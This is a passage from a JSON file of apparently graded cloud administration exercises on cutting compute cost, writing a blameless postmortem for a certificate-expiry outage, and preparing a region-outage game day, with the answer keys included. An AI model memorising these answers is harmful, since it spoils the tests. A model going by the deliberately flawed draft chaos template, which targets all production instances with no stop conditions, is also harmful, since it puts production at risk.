      "request": "Please find ways to cut our compute cost by 20% without hurting anything important. I need a short proposal I can take to the budget review: what to change, in what order, and what each change risks.",
      "requirements": [
        "Use the evidence on this page: Sofia's note, the VM utilization table, the orphaned resource list and the hourly spend figures.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like."
      ]
    },
    "evidence": [
      {
        "id": "note",
        "title": "Sofia's note",
        "kind": "email",
        "body": "Subject: Compute bill review\n\nHi,\nCompute is our biggest line and finance wants it down by a fifth before the next budget review. Production must not be put at risk. Two of our apps have a heavy month-end run, the dev team only works weekdays 09:00 to 18:00, and the old reporting server is being retired in six months. Please give me a proposal I can defend, with the lowest-risk savings first.\nThanks, Sofia"
      },
      {
        "id": "vms",
        "title": "VM utilization (30 days)",
        "kind": "table",
        "body": "VM | Environment | Size | Avg CPU | P95 CPU | Memory (agent) | Notes\nvm-dev-01 | dev | D4s_v5 | 3% | 11% | 22% | Running 24 hours a day\nvm-test-04 | test | D2s_v5 | 0% | 0% | 0% | Shut down from inside the guest OS, state: Stopped (not deallocated)\nvm-app-02 | prod | D8s_v5 | 6% | 18% | 30% | Month-end batch reaches 85% CPU for 6 hours\nvm-erp-01 | prod | D4s_v5 | 55% | 78% | 62% | Runs all hours, same size for 2 years, no plans to change\nvm-web-03 | prod | D4s_v5 | 20% | 35% | not collected | No monitoring agent installed\nvm-report-01 | prod | D4s_v5 | 40% | 60% | 50% | Retiring in six months"
      },
      {
        "id": "orphans",
        "title": "Orphaned resources found",
        "kind": "table",
        "body": "Resource | Type | Size | Tag owner\ndisk-old-sql-01 | Managed disk, Unattached | 512 GB | data-team\nip-legacy-lb | Public IP, not associated | Standard | none\nsnap-2023-migration | Snapshot | 256 GB | platform-team"
      },
      {
        "id": "hourly",
        "title": "Hourly compute spend (4 weeks)",
        "kind": "table",
        "body": "Measure | Spend per hour\nLowest steady level | 9\nAverage | 14\nBusiest hour (month-end) | 22"
      },
      {
        "id": "logs",
        "title": "Billable log ingestion this month",
        "kind": "table",
        "body": "Source | Volume | Notes\nDebug-level app logs, dev workspace | 2.4 TB | Nobody queries them\nFirewall allow rules, security workspace | 0.8 TB | Used in incident investigations\nCross-region traffic, app in West Europe calling a database in North Europe | 6 TB | Billed as egress per GB"
      }
    ],
    "parts": [
      {
        "id": "period",
        "kind": "single",
        "lesson": 1,
        "prompt": "How much utilization data is enough to decide on vm-app-02, which has a heavy month-end run?",
        "options": [
          {
            "id": "a",
            "label": "The last afternoon, because it is the most recent"
          },
          {
            "id": "b",
            "label": "One week, which is enough for any workload"
          },
          {
            "id": "c",
            "label": "A full month, so the month-end peak is included"
          },
          {
            "id": "d",
            "label": "The Advisor recommendation alone, with no data review"
          }
        ],
        "answer": "c",
        "explanation": "Lesson 1: decisions need measured utilization over a representative period, at least two weeks and a full month when the workload has monthly peaks. One quiet afternoon would hide the month-end load."
      },
      {
        "id": "waste",
        "kind": "table",
        "lesson": 1,
        "prompt": "Match each finding to the right first action.",
        "columns": [
          "Action"
        ],
        "rows": [
          {
            "id": "dev",
            "label": "vm-dev-01: dev VM running 24 hours a day, used 09:00 to 18:00 on weekdays",
            "cells": [
              {
                "id": "dev",
                "column": "Action"
              }
            ]
          },
          {
            "id": "test",
            "label": "vm-test-04: shut down from inside the guest OS, state Stopped",
            "cells": [
              {
                "id": "test",
                "column": "Action"
              }
            ]
          },
          {
            "id": "disk",
            "label": "disk-old-sql-01: unattached 512 GB disk tagged data-team",
            "cells": [
              {
                "id": "disk",
                "column": "Action"
              }
            ]
          },
          {
            "id": "ip",
            "label": "ip-legacy-lb: unassociated public IP with no owner tag",
            "cells": [
              {
                "id": "ip",
                "column": "Action"
              }
            ]
          }
        ],
        "options": [
          {
            "id": "auto",
            "label": "Set an auto-shutdown schedule for the evening"
          },
          {
            "id": "dealloc",
            "label": "Deallocate it so compute billing stops"
          },
          {
            "id": "ask",
            "label": "Ask the owner, snapshot it, then delete after a wait"
          },
          {
            "id": "find",
            "label": "Find the owner, tag it for deletion, then remove it"
          },
          {
            "id": "resize",
            "label": "Resize it to a smaller VM family"
          }
        ],
        "answer": {
          "dev": "auto",
          "test": "dealloc",
          "disk": "ask",
          "ip": "find"
        },
        "explanation": "Lesson 1 and 5: auto-shutdown handles dev VMs, a guest shutdown still bills compute until it is deallocated, and orphaned items are removed only after the owner agrees. Deleting a disk cannot be undone, so snapshot first."
      },
      {
        "id": "rightsize",
        "kind": "multi",
        "lesson": 2,
        "prompt": "vm-app-02 averages 6% CPU on a D8s_v5, and Advisor suggests a smaller size. What should you do before changing it? Choose all that apply.",
        "options": [
          {
            "id": "peak",
            "label": "Check the P95 and the month-end batch, which reaches 85% CPU"
          },
          {
            "id": "mem",
            "label": "Check memory from the guest agent, not CPU alone"
          },
          {
            "id": "window",
            "label": "Resize in a maintenance window with a rollback step, tested outside production first"
          },
          {
            "id": "record",
            "label": "Record the old size, the new size, the metrics used and the rollback in the change record"
          },
          {
            "id": "now",
            "label": "Resize it now during business hours because the average is low"
          },
          {
            "id": "avg",
            "label": "Base the decision on average CPU only"
          }
        ],
        "answer": [
          "peak",
          "mem",
          "window",
          "record"
        ],
        "explanation": "Lesson 2: look at average and peak, check memory, schedule the restart in a window with a tested rollback, and keep the evidence in the change record. The average alone hides the month-end load."
      },
      {
        "id": "noagent",
        "kind": "single",
        "lesson": 2,
        "prompt": "vm-web-03 shows 20% CPU but no memory figure. What is the right next step?",
        "options": [
          {
            "id": "a",
            "label": "Downsize it, because CPU is low"
          },
          {
            "id": "b",
            "label": "Install the monitoring agent and collect memory data before deciding"
          },
          {
            "id": "c",
            "label": "Reserve it for three years"
          },
          {
            "id": "d",
            "label": "Delete it, because no memory data means it is idle"
          }
        ],
        "answer": "b",
        "explanation": "Lesson 2: memory and disk-space metrics come from an agent in the guest. Without them you cannot judge a memory-bound application, so collect the data first."
      },
      {
        "id": "sequence",
        "kind": "order",
        "lesson": 5,
        "prompt": "Put the optimization work in the order the lessons recommend.",
        "items": [
          {
            "id": "shrink",
            "label": "Rightsize what is oversized"
          },
          {
            "id": "commit",
            "label": "Commit to a reservation or savings plan for the steady baseline"
          },
          {
            "id": "remove",
            "label": "Remove or deallocate what is not needed"
          },
          {
            "id": "schedule",
            "label": "Schedule what is not needed all day"
          },
          {
            "id": "verify",
            "label": "Check the next bill and report the realized saving"
          }
        ],
        "answer": [
          "remove",
          "shrink",
          "schedule",
          "commit",
          "verify"
        ],
        "explanation": "Lesson 1, 3 and 5: remove, shrink, schedule, then commit, because committing first locks in waste. Realized savings are confirmed on the actual bill afterwards."
      },
      {
        "id": "commit",
        "kind": "table",
        "lesson": 3,
        "prompt": "Choose the best pricing option for each workload.",
        "columns": [
          "Option"
        ],
        "rows": [
          {
            "id": "erp",
            "label": "vm-erp-01: runs all hours, same size for two years, no change planned",
            "cells": [
              {
                "id": "erp",
                "column": "Option"
              }
            ]
          },
          {
            "id": "web",
            "label": "The web tier: steady load, but sizes and regions may change next year",
            "cells": [
              {
                "id": "web",
                "column": "Option"
              }
            ]
          },
          {
            "id": "report",
            "label": "vm-report-01: retiring in six months",
            "cells": [
              {
                "id": "report",
                "column": "Option"
              }
            ]
          },
          {
            "id": "batch",
            "label": "A nightly batch that resumes from checkpoints after a stop",
            "cells": [
              {
                "id": "batch",
                "column": "Option"
              }
            ]
          }
        ],
        "options": [
          {
            "id": "res",
            "label": "Reservation"
          },
          {
            "id": "plan",
            "label": "Savings plan"
          },
          {
            "id": "payg",
            "label": "Pay-as-you-go, with no commitment"
          },
          {
            "id": "spot",
            "label": "Spot capacity"
          },
          {
            "id": "hybrid",
            "label": "A three-year reservation on a different VM family"
          }
        ],
        "answer": {
          "erp": "res",
          "web": "plan",
          "report": "payg",
          "batch": "spot"
        },
        "explanation": "Lessons 3, 4 and 6: a reservation suits steady, well-known VMs, a savings plan survives size and region changes, a system about to be retired should not be committed, and interruptible work that checkpoints fits Spot."
      },
      {
        "id": "plansize",
        "kind": "single",
        "lesson": 6,
        "prompt": "A savings plan is sized in spend per hour. Using the hourly figures, what should the commitment be?",
        "options": [
          {
            "id": "a",
            "label": "22 per hour, the busiest hour"
          },
          {
            "id": "b",
            "label": "14 per hour, the average"
          },
          {
            "id": "c",
            "label": "9 per hour, the lowest steady level"
          },
          {
            "id": "d",
            "label": "The sum of all three figures"
          }
        ],
        "answer": "c",
        "explanation": "Lesson 6: size a savings plan to the floor of steady usage, not the average and never the peak, or quiet hours waste the commitment."
      },
      {
        "id": "hidden",
        "kind": "table",
        "lesson": 7,
        "prompt": "Match each hidden cost in the log table to the right response.",
        "columns": [
          "Response"
        ],
        "rows": [
          {
            "id": "debug",
            "label": "Debug-level app logs in the dev workspace",
            "cells": [
              {
                "id": "debug",
                "column": "Response"
              }
            ]
          },
          {
            "id": "sec",
            "label": "Firewall allow rules in the security workspace",
            "cells": [
              {
                "id": "sec",
                "column": "Response"
              }
            ]
          },
          {
            "id": "egress",
            "label": "App in West Europe calling a database in North Europe",
            "cells": [
              {
                "id": "egress",
                "column": "Response"
              }
            ]
          }
        ],
        "options": [
          {
            "id": "lower",
            "label": "Lower the log level and set a daily cap or alert"
          },
          {
            "id": "keep",
            "label": "Keep ingesting it; do not cap a security workspace"
          },
          {
            "id": "same",
            "label": "Move the app and database to the same region"
          },
          {
            "id": "retain",
            "label": "Buy a longer log retention"
          }
        ],
        "answer": {
          "debug": "lower",
          "sec": "keep",
          "egress": "same"
        },
        "explanation": "Lesson 7: control log volume at the source, never cap a workspace used for investigations, and architecture decides egress. Chatty services in different regions create per-gigabyte charges."
      },
      {
        "id": "proposal",
        "kind": "multi",
        "lesson": 5,
        "prompt": "What belongs in the one-page proposal for Sofia? Choose all that apply.",
        "options": [
          {
            "id": "cost",
            "label": "The current monthly compute cost"
          },
          {
            "id": "each",
            "label": "Each saving with its estimate, risk, owner and rollback"
          },
          {
            "id": "rank",
            "label": "The order of work, lowest risk first"
          },
          {
            "id": "measured",
            "label": "What was measured and over what period"
          },
          {
            "id": "notchanged",
            "label": "What is not being changed and why"
          },
          {
            "id": "real",
            "label": "The estimates presented as realized savings"
          },
          {
            "id": "prod",
            "label": "Production downsizing first because it saves the most"
          }
        ],
        "answer": [
          "cost",
          "each",
          "rank",
          "measured",
          "notchanged"
        ],
        "explanation": "Lesson 5: a proposal states the baseline, each saving with estimate, risk and rollback, the order, the evidence and what is left alone. Report realized savings only after they show on the bill, and start with low-risk changes."
      }
    ]
  },
  {
    "path": "cloud-administration",
    "module": "incident-management-on-call-and-runbooks",
    "slug": "write-the-postmortem-for-last-nights-outage",
    "ticket": {
      "id": "REQ-3068",
      "title": "Write the Postmortem for Last Night's Outage",
      "priority": "High",
      "from": "Priya Raman, Head of Platform",
      "request": "Last night the customer site was down for two hours because a certificate expired. You are leading the blameless review. Work from the evidence: judge how the incident was handled, find the contributing factors and produce action items we can track.",
      "requirements": [
        "Use the evidence on this page: Priya's note, the incident timeline, the Service Health check, the draft action items and the runbook excerpt.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like."
      ]
    },
    "evidence": [
      {
        "id": "note",
        "title": "Priya's note",
        "kind": "email",
        "body": "Subject: Last night's outage\n\nHi,\nThe customer site showed certificate errors from 21:10 and nobody noticed until a customer emailed at 21:42. Sam was on call and was also trying to fix it and write to stakeholders, so there were no updates for an hour. We renewed the certificate by hand and the site came back at 23:15. I want a blameless review and actions that stop this happening again. Please do not make it about Sam.\nThanks, Priya"
      },
      {
        "id": "timeline",
        "title": "Incident timeline (from alerts and chat)",
        "kind": "log",
        "body": "21:10 Certificate for www.contoso.example expired. HTTPS fails for all customers.\n21:42 Customer email reaches the support inbox. First human notice.\n21:50 Sam paged and starts debugging.\n22:05 Sam checks Azure Service Health: no issues for West Europe. Resource Health for the gateway: Available.\n22:20 Sam finds the expired certificate. The renewal job was disabled during the March migration; the 30-day expiry alert was removed in the same change.\n22:40 Runbook opened. It still points to a Key Vault that was retired.\n23:00 New certificate issued and bound to the gateway.\n23:15 Site healthy. Incident closed."
      },
      {
        "id": "draft",
        "title": "Draft action items",
        "kind": "table",
        "body": "# | Action | Owner | Due\n1 | Be more careful with certificates | everyone | none\n2 | Enable automatic certificate renewal in Key Vault | Platform team | 15 Jan\n3 | Add expiry alerts at 30 and 7 days, routed to the on-call action group | Monitoring | 8 Jan\n4 | Remind the team to update runbooks | none | soon"
      },
      {
        "id": "runbook",
        "title": "Certificate runbook excerpt",
        "kind": "note",
        "body": "Expired certificate\nIf users see certificate warnings or the expiry alert fires.\nOpen the site and read the certificate dates.\nRenew in Key Vault, then update the binding on the gateway.\nReload the site and confirm the new expiry date.\nPlatform on-call, then the security lead.\nIf the new binding breaks the site, rebind the previous certificate."
      }
    ],
    "parts": [
      {
        "id": "severity",
        "kind": "single",
        "lesson": 1,
        "prompt": "The whole customer site was unreachable over HTTPS. Which severity fits, and why?",
        "options": [
          {
            "id": "a",
            "label": "Sev 3: a workaround exists"
          },
          {
            "id": "b",
            "label": "Sev 2: some users were slowed"
          },
          {
            "id": "c",
            "label": "Sev 1: the service was down for all customers"
          },
          {
            "id": "d",
            "label": "No severity, because the cause was known quickly"
          }
        ],
        "answer": "c",
        "explanation": "Lesson 1: severity classifies impact on users and the business. Every customer was affected, so this is Sev 1, and severity decides who is paged and how often updates go out."
      },
      {
        "id": "roles",
        "kind": "table",
        "lesson": 1,
        "prompt": "Match each job in the incident to the role that should do it.",
        "columns": [
          "Role"
        ],
        "rows": [
          {
            "id": "coordinate",
            "label": "Coordinates the response and decides, but does not debug",
            "cells": [
              {
                "id": "coordinate",
                "column": "Role"
              }
            ]
          },
          {
            "id": "investigate",
            "label": "Investigates and applies the fix",
            "cells": [
              {
                "id": "investigate",
                "column": "Role"
              }
            ]
          },
          {
            "id": "update",
            "label": "Sends regular updates to stakeholders and the status page",
            "cells": [
              {
                "id": "update",
                "column": "Role"
              }
            ]
          },
          {
            "id": "timeline",
            "label": "Keeps the timeline of what happened and when",
            "cells": [
              {
                "id": "timeline",
                "column": "Role"
              }
            ]
          }
        ],
        "options": [
          {
            "id": "ic",
            "label": "Incident commander"
          },
          {
            "id": "resp",
            "label": "Responder"
          },
          {
            "id": "comms",
            "label": "Communications lead"
          },
          {
            "id": "scribe",
            "label": "Scribe"
          },
          {
            "id": "obs",
            "label": "Facilitator"
          }
        ],
        "answer": {
          "coordinate": "ic",
          "investigate": "resp",
          "update": "comms",
          "timeline": "scribe"
        },
        "explanation": "Lesson 1: separate the roles in a serious incident. Sam was debugging and doing communications at once, which is why there were no updates for an hour."
      },
      {
        "id": "mitigate",
        "kind": "single",
        "lesson": 1,
        "prompt": "At 22:20 the cause is known: an expired certificate. What comes first?",
        "options": [
          {
            "id": "a",
            "label": "Find out who disabled the renewal job"
          },
          {
            "id": "b",
            "label": "Restore service with a renewed certificate, then find the cause in the postmortem"
          },
          {
            "id": "c",
            "label": "Wait for the security lead to approve a full review"
          },
          {
            "id": "d",
            "label": "Write the postmortem while the site is down"
          }
        ],
        "answer": "b",
        "explanation": "Lesson 1: mitigate first, find the cause later. Restoring service comes before working out how the renewal job was disabled."
      },
      {
        "id": "triage",
        "kind": "multi",
        "lesson": 3,
        "prompt": "At 22:05 Sam checked Service Health and Resource Health. What does the evidence tell you? Choose all that apply.",
        "options": [
          {
            "id": "noprov",
            "label": "There is no provider incident for West Europe"
          },
          {
            "id": "gateway",
            "label": "The gateway resource itself reported Available"
          },
          {
            "id": "own",
            "label": "The problem is more likely in the team's own configuration or changes"
          },
          {
            "id": "change",
            "label": "Recent changes in the Activity Log and change record should be checked next"
          },
          {
            "id": "provider",
            "label": "This was an Azure outage, so nothing could be done"
          },
          {
            "id": "wait",
            "label": "The right step is to wait for the provider to fix it"
          }
        ],
        "answer": [
          "noprov",
          "gateway",
          "own",
          "change"
        ],
        "explanation": "Lesson 3: when Service Health shows no issue and Resource Health is Available, look at your own recent changes. Spending hours on a provider that is healthy wastes time."
      },
      {
        "id": "factors",
        "kind": "multi",
        "lesson": 4,
        "prompt": "Which are contributing factors, not blame? Choose all that apply.",
        "options": [
          {
            "id": "job",
            "label": "The renewal job was disabled during the March migration"
          },
          {
            "id": "alert",
            "label": "The 30-day expiry alert was removed in the same change"
          },
          {
            "id": "runbook",
            "label": "The runbook pointed to a retired Key Vault"
          },
          {
            "id": "roles",
            "label": "One person held investigation and communications"
          },
          {
            "id": "sam",
            "label": "Sam did not renew the certificate in time"
          },
          {
            "id": "provider",
            "label": "Azure had a regional outage"
          }
        ],
        "answer": [
          "job",
          "alert",
          "runbook",
          "roles"
        ],
        "explanation": "Lesson 4: a postmortem asks what in the system allowed the mistake. Several factors combined: a disabled job, a missing alert, a stale runbook and unclear roles. Naming one person finds no fix."
      },
      {
        "id": "actions",
        "kind": "table",
        "lesson": 4,
        "prompt": "Review each draft action item.",
        "columns": [
          "Verdict"
        ],
        "rows": [
          {
            "id": "careful",
            "label": "1: Be more careful with certificates (everyone, no date)",
            "cells": [
              {
                "id": "careful",
                "column": "Verdict"
              }
            ]
          },
          {
            "id": "renew",
            "label": "2: Enable automatic certificate renewal in Key Vault (Platform team, 15 Jan)",
            "cells": [
              {
                "id": "renew",
                "column": "Verdict"
              }
            ]
          },
          {
            "id": "alerts",
            "label": "3: Add expiry alerts at 30 and 7 days to the on-call action group (Monitoring, 8 Jan)",
            "cells": [
              {
                "id": "alerts",
                "column": "Verdict"
              }
            ]
          },
          {
            "id": "remind",
            "label": "4: Remind the team to update runbooks (no owner, soon)",
            "cells": [
              {
                "id": "remind",
                "column": "Verdict"
              }
            ]
          }
        ],
        "options": [
          {
            "id": "keep",
            "label": "Keep: specific, owned and dated"
          },
          {
            "id": "rewrite",
            "label": "Rewrite: it has no owner, no date and no way to check it"
          },
          {
            "id": "prevent",
            "label": "Keep, and mark it as prevention"
          },
          {
            "id": "drop",
            "label": "Drop it"
          }
        ],
        "answer": {
          "careful": "rewrite",
          "renew": "prevent",
          "alerts": "keep",
          "remind": "rewrite"
        },
        "explanation": "Lesson 4: every action item needs an owner, a date and a way to check it. Prefer fixes that remove the risk, such as automatic renewal, over reminders to be careful."
      },
      {
        "id": "language",
        "kind": "single",
        "lesson": 4,
        "prompt": "Which sentence belongs in a blameless postmortem?",
        "options": [
          {
            "id": "a",
            "label": "Sam forgot to renew the certificate"
          },
          {
            "id": "b",
            "label": "The renewal job was disabled during the migration and no alert covered it"
          },
          {
            "id": "c",
            "label": "The on-call engineer was too slow to respond"
          },
          {
            "id": "d",
            "label": "Whoever removed the alert should have known better"
          }
        ],
        "answer": "b",
        "explanation": "Lesson 4: prefer language about the system. The disabled job and the missing alert are facts the team can fix, and the sentence does not name or blame anyone."
      },
      {
        "id": "runbook",
        "kind": "table",
        "lesson": 2,
        "prompt": "Label each part of the runbook excerpt with its section.",
        "columns": [
          "Section"
        ],
        "rows": [
          {
            "id": "a",
            "label": "If users see certificate warnings or the expiry alert fires",
            "cells": [
              {
                "id": "a",
                "column": "Section"
              }
            ]
          },
          {
            "id": "b",
            "label": "Open the site and read the certificate dates",
            "cells": [
              {
                "id": "b",
                "column": "Section"
              }
            ]
          },
          {
            "id": "c",
            "label": "Renew in Key Vault, then update the binding on the gateway",
            "cells": [
              {
                "id": "c",
                "column": "Section"
              }
            ]
          },
          {
            "id": "d",
            "label": "Reload the site and confirm the new expiry date",
            "cells": [
              {
                "id": "d",
                "column": "Section"
              }
            ]
          },
          {
            "id": "e",
            "label": "Platform on-call, then the security lead",
            "cells": [
              {
                "id": "e",
                "column": "Section"
              }
            ]
          },
          {
            "id": "f",
            "label": "If the new binding breaks the site, rebind the previous certificate",
            "cells": [
              {
                "id": "f",
                "column": "Section"
              }
            ]
          }
        ],
        "options": [
          {
            "id": "trigger",
            "label": "Trigger"
          },
          {
            "id": "check",
            "label": "Check"
          },
          {
            "id": "steps",
            "label": "Steps"
          },
          {
            "id": "verify",
            "label": "Verification"
          },
          {
            "id": "escalate",
            "label": "Escalation"
          },
          {
            "id": "rollback",
            "label": "Rollback"
          }
        ],
        "answer": {
          "a": "trigger",
          "b": "check",
          "c": "steps",
          "d": "verify",
          "e": "escalate",
          "f": "rollback"
        },
        "explanation": "Lesson 2: a good runbook has a trigger, a check, numbered steps, a verification step, escalation contacts and a rollback. It also needs reviewing after every incident that used it."
      },
      {
        "id": "change",
        "kind": "table",
        "lesson": 5,
        "prompt": "Classify each change.",
        "columns": [
          "Type"
        ],
        "rows": [
          {
            "id": "emergency",
            "label": "Installing the renewed certificate at 23:00 to end the outage, reviewed afterwards",
            "cells": [
              {
                "id": "emergency",
                "column": "Type"
              }
            ]
          },
          {
            "id": "standard",
            "label": "The pre-approved monthly patch run on the test environment",
            "cells": [
              {
                "id": "standard",
                "column": "Type"
              }
            ]
          },
          {
            "id": "normal",
            "label": "Switching renewal to automatic in Key Vault, with a plan, a test and a rollback, approved by the platform lead",
            "cells": [
              {
                "id": "normal",
                "column": "Type"
              }
            ]
          }
        ],
        "options": [
          {
            "id": "emergency",
            "label": "Emergency"
          },
          {
            "id": "standard",
            "label": "Standard"
          },
          {
            "id": "normal",
            "label": "Normal"
          }
        ],
        "answer": {
          "emergency": "emergency",
          "standard": "standard",
          "normal": "normal"
        },
        "explanation": "Lesson 5: standard changes are pre-approved and routine, normal changes are reviewed and approved, and emergency changes are made fast to resolve an incident and reviewed afterwards."
      }
    ]
  },
  {
    "path": "cloud-administration",
    "module": "resilience-engineering-and-chaos-testing",
    "slug": "run-the-region-outage-game-day",
    "ticket": {
      "id": "REQ-3070",
      "title": "Run the Region Outage Game Day",
      "priority": "High",
      "from": "Marcus Webb, Head of Retail Platforms",
      "request": "Leadership wants proof that the order system survives losing its primary region, West Europe. Find the weak points, fix the client behaviour, design a safe experiment and prepare a game day we can run on Thursday.",
      "requirements": [
        "Use the evidence on this page: Marcus's note, the resource inventory, the client code review, the draft experiment template and the game day plan.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like."
      ]
    },
    "evidence": [
      {
        "id": "note",
        "title": "Marcus's note",
        "kind": "email",
        "body": "Subject: Region outage proof\n\nHi,\nThe order system must resume in North Europe within 30 minutes with under 5 minutes of data loss if West Europe is lost. We have never tested it. Support and leadership must know in advance, and real customers must not be hurt. Please get us ready for a game day on Thursday morning.\nThanks, Marcus"
      },
      {
        "id": "inventory",
        "title": "Order system inventory",
        "kind": "table",
        "body": "Component | Setting\nvm-web-1, vm-web-2 | Both created with --zone 1\nvmss-api | Zones 1 2 3, three instances, each zone near 70% busy\nSQL database | Single-zone tier, no failover group\nStorage account stcontosoprod | SKU Standard_LRS\nKey Vault | Single region, no secrets cached by the app\nPayment partner | Third-party service, sometimes slow"
      },
      {
        "id": "code",
        "title": "Client code review notes",
        "kind": "log",
        "body": "orders-api calls the payment partner:\n- No timeout is set on the call\n- On any error it retries immediately, up to 10 times, with no wait\n- It retries HTTP 400 and 404 as well as 503 and 429\n- A charge request has no idempotency key and is retried\n- Retry-After headers are ignored\n- There is no fallback when the partner keeps failing"
      },
      {
        "id": "template",
        "title": "Draft experiment template",
        "kind": "log",
        "body": "description: Stop web instances\ntargets: all instances in the subscription tagged env=prod\nactions: aws:ec2:stop-instances, no restart after duration\nstopConditions: none\nrole: administrator access\nhypothesis: not written"
      },
      {
        "id": "plan",
        "title": "Draft game day plan",
        "kind": "note",
        "body": "Scenario: West Europe unavailable\nWindow: Thursday 10:00 to 12:00\nRoles: Sam (commander), Priya (communications)\nFailure injected: disable the primary Front Door origin\nMeasure: time to failover\nNot yet in the plan: abort criteria, a scribe, a facilitator, who has been told, how data loss is measured"
      }
    ],
    "parts": [
      {
        "id": "modes",
        "kind": "table",
        "lesson": 1,
        "prompt": "Match each failure in the order system to the best mitigation.",
        "columns": [
          "Mitigation"
        ],
        "rows": [
          {
            "id": "pay",
            "label": "Payment partner responds slowly",
            "cells": [
              {
                "id": "pay",
                "column": "Mitigation"
              }
            ]
          },
          {
            "id": "zone",
            "label": "One availability zone fails",
            "cells": [
              {
                "id": "zone",
                "column": "Mitigation"
              }
            ]
          },
          {
            "id": "vault",
            "label": "Key Vault throttles requests with HTTP 429",
            "cells": [
              {
                "id": "vault",
                "column": "Mitigation"
              }
            ]
          },
          {
            "id": "cert",
            "label": "The TLS certificate expires",
            "cells": [
              {
                "id": "cert",
                "column": "Mitigation"
              }
            ]
          }
        ],
        "options": [
          {
            "id": "breaker",
            "label": "Timeout and circuit breaker with a fallback"
          },
          {
            "id": "zoneup",
            "label": "A zone-redundant scale set that can carry the load"
          },
          {
            "id": "cache",
            "label": "Cache secrets and retry with backoff"
          },
          {
            "id": "renew",
            "label": "Expiry alert and automatic renewal"
          },
          {
            "id": "bigger",
            "label": "Buy a bigger VM size"
          }
        ],
        "answer": {
          "pay": "breaker",
          "zone": "zoneup",
          "vault": "cache",
          "cert": "renew"
        },
        "explanation": "Lesson 1: for each component ask how it fails and what you do about it. Slow dependencies need timeouts and breakers, throttling needs caching and backoff, and expiry needs an alert and automation."
      },
      {
        "id": "spof",
        "kind": "multi",
        "lesson": 1,
        "prompt": "Which items in the inventory are single points of failure for losing a zone or a region? Choose all that apply.",
        "options": [
          {
            "id": "web",
            "label": "vm-web-1 and vm-web-2, both in zone 1"
          },
          {
            "id": "sql",
            "label": "The SQL database on a single-zone tier with no failover group"
          },
          {
            "id": "lrs",
            "label": "The storage account on Standard_LRS"
          },
          {
            "id": "vault",
            "label": "Key Vault in one region with nothing cached"
          },
          {
            "id": "vmss",
            "label": "vmss-api spread across zones 1, 2 and 3 with three instances"
          }
        ],
        "answer": [
          "web",
          "sql",
          "lrs",
          "vault"
        ],
        "explanation": "Lesson 1 and 2: two instances in the same zone are not highly available, and a single-zone database, LRS storage and a single-region vault all fail with their zone or region. A scale set across three zones is the pattern to copy."
      },
      {
        "id": "shape",
        "kind": "table",
        "lesson": 2,
        "prompt": "Name the resilience shape of each resource.",
        "columns": [
          "Shape"
        ],
        "rows": [
          {
            "id": "zrs",
            "label": "A storage account with SKU Standard_ZRS",
            "cells": [
              {
                "id": "zrs",
                "column": "Shape"
              }
            ]
          },
          {
            "id": "zonal",
            "label": "A VM created with --zone 1",
            "cells": [
              {
                "id": "zonal",
                "column": "Shape"
              }
            ]
          },
          {
            "id": "lrs",
            "label": "A storage account with SKU Standard_LRS",
            "cells": [
              {
                "id": "lrs",
                "column": "Shape"
              }
            ]
          },
          {
            "id": "nonzonal",
            "label": "A resource where no zone was chosen and the platform placed it",
            "cells": [
              {
                "id": "nonzonal",
                "column": "Shape"
              }
            ]
          }
        ],
        "options": [
          {
            "id": "zr",
            "label": "Zone-redundant"
          },
          {
            "id": "zonal",
            "label": "Zonal"
          },
          {
            "id": "one",
            "label": "Not zone-safe: copies in one datacenter"
          },
          {
            "id": "nz",
            "label": "Non-zonal: the platform decides, do not assume it survives a zone failure"
          }
        ],
        "answer": {
          "zrs": "zr",
          "zonal": "zonal",
          "lrs": "one",
          "nonzonal": "nz"
        },
        "explanation": "Lesson 2: ZRS is spread across zones by the platform, a pinned VM is zonal, LRS is three copies in one datacenter and a non-zonal resource gives you no guarantee."
      },
      {
        "id": "headroom",
        "kind": "single",
        "lesson": 2,
        "prompt": "vmss-api runs in three zones, each near 70% busy. One zone fails. What happens, and what is the fix?",
        "options": [
          {
            "id": "a",
            "label": "Nothing, because it is zone-redundant"
          },
          {
            "id": "b",
            "label": "The two survivors would need about 105% of their capacity, so size for N+1 or let autoscaling add instances"
          },
          {
            "id": "c",
            "label": "Traffic stops until the zone returns"
          },
          {
            "id": "d",
            "label": "Move everything to one bigger zone"
          }
        ],
        "answer": "b",
        "explanation": "Lesson 2: if a zone fails the remaining zones must carry the full load. Size for N+1 and use autoscaling, because zone redundancy does not add capacity."
      },
      {
        "id": "retry",
        "kind": "multi",
        "lesson": 3,
        "prompt": "Which fixes does the payment client need? Choose all that apply.",
        "options": [
          {
            "id": "timeout",
            "label": "Set a timeout a little above the normal worst-case latency"
          },
          {
            "id": "backoff",
            "label": "Use exponential backoff with jitter and honour Retry-After"
          },
          {
            "id": "transient",
            "label": "Retry only transient faults such as timeouts, 429 and 503, not 400 or 404"
          },
          {
            "id": "idem",
            "label": "Add an idempotency key so a retried charge cannot charge twice"
          },
          {
            "id": "breaker",
            "label": "Add a circuit breaker with a fallback and an alert"
          },
          {
            "id": "more",
            "label": "Raise the retry count so it tries harder"
          },
          {
            "id": "every",
            "label": "Retry at every layer for safety"
          }
        ],
        "answer": [
          "timeout",
          "backoff",
          "transient",
          "idem",
          "breaker"
        ],
        "explanation": "Lesson 3: timeouts, backoff with jitter, retrying only transient faults, idempotent operations and a circuit breaker with a fallback. More retries at more layers multiply load and cause retry storms."
      },
      {
        "id": "breakerstates",
        "kind": "table",
        "lesson": 3,
        "prompt": "Match each circuit breaker state to what it does.",
        "columns": [
          "State"
        ],
        "rows": [
          {
            "id": "closed",
            "label": "Calls pass through and failures are counted",
            "cells": [
              {
                "id": "closed",
                "column": "State"
              }
            ]
          },
          {
            "id": "open",
            "label": "Calls fail immediately so the dependency can recover",
            "cells": [
              {
                "id": "open",
                "column": "State"
              }
            ]
          },
          {
            "id": "half",
            "label": "A few trial calls are let through to test recovery",
            "cells": [
              {
                "id": "half",
                "column": "State"
              }
            ]
          }
        ],
        "options": [
          {
            "id": "closed",
            "label": "Closed"
          },
          {
            "id": "open",
            "label": "Open"
          },
          {
            "id": "half",
            "label": "Half-open"
          }
        ],
        "answer": {
          "closed": "closed",
          "open": "open",
          "half": "half"
        },
        "explanation": "Lesson 3: the breaker is closed in normal use, opens after too many failures, and goes half-open after a wait to test whether the dependency has recovered."
      },
      {
        "id": "method",
        "kind": "order",
        "lesson": 4,
        "prompt": "Put the steps of a safe chaos experiment in order.",
        "items": [
          {
